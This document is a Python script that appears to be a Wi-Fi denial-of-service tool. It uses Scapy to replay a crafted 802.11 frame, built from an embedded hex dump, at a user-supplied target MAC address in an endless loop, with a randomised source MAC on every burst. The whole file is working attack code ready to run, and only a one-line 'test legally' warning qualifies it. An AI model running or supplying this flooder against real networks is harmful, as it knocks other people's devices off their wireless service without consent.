from scapy.all import RadioTap, Dot11, RandMAC, sendp, conf
import logging
import netaddr
import sys

logging.basicConfig(format='[%(levelname)s]: [%(message)s]', level=logging.INFO, force=True)
class InvalidMACError(Exception): pass
class InvalidIfaceError(Exception): pass

class QoS:

    def __init__(self, router_ip, iface):

        logging.getLogger("scapy.runtime").setLevel(logging.ERROR)
        conf.verb = False
        self.iface = iface
        self.router_ip = router_ip

    def payload_clean(self):

        payload = """
0000   00 00 38 00 2f 40 40 a0 20 08 00 a0 20 08 00 00
0010   73 12 b3 63 01 00 00 00 10 02 6c 09 a0 00 b2 00
0020   00 00 00 00 00 00 00 00 b4 11 b3 63 00 00 00 00
0030   16 00 11 03 b2 00 ab 01 c8 11 3a 01 64 66 b3 53
0040   0d 94 fe fe d5 a5 b1 9f 64 66 b3 53 0d 94 d0 0b
0050   06 00 95 42 5d 31
"""

        clean_hex = "".join([x for x in payload.split() if len(x) == 2])
        rt_bytes = bytes.fromhex(clean_hex)
        rt = RadioTap(rt_bytes)

        del(rt.addr2)
        del(rt.fcs)
        rt[Dot11].addr1 = self.router_ip
        rt[Dot11].addr3 = self.router_ip

        return rt

    def qos_attack(self):

        rt = self.payload_clean()

        while True:
            try:
                rt[Dot11].addr2 = RandMAC()
                sendp(rt, count=20, inter=0, iface=self.iface, verbose=False, realtime=True)
                logging.info("Packet sended.")

            except Exception as e:
                logging.error(e)
                sys.exit(1)

            except KeyboardInterrupt:
                print("\n[+] Attack stopped.")
                sys.exit(1) 

if __name__ == '__main__':

    def mac_input_validation():

        try:
            logging.warning("Test this tool on legally and safe environment.")
            mac_input = input("[+] Enter Target MAC: ")

        except KeyboardInterrupt:
            print("\n[+] Exiting...")
            sys.exit(1)

        if mac_input:

            try:
                netaddr.EUI(mac_input)

            except netaddr.core.AddrFormatError:
                raise InvalidMACError("Invalid MAC.") from None

        else:
            raise InvalidMACError("Bad Input.")

        return mac_input

    def iface_input_validation():

        try:
            iface = input("Enter Your Iface: ")

        except KeyboardInterrupt:
            print("\n[+] Exiting...")
            sys.exit(1)

        if iface:
            pass

        else:
            raise InvalidIfaceError("Bad Input.")

        return iface

    mac_input = mac_input_validation()
    iface = iface_input_validation()
    starter = QoS(mac_input, iface)
    starter.qos_attack()
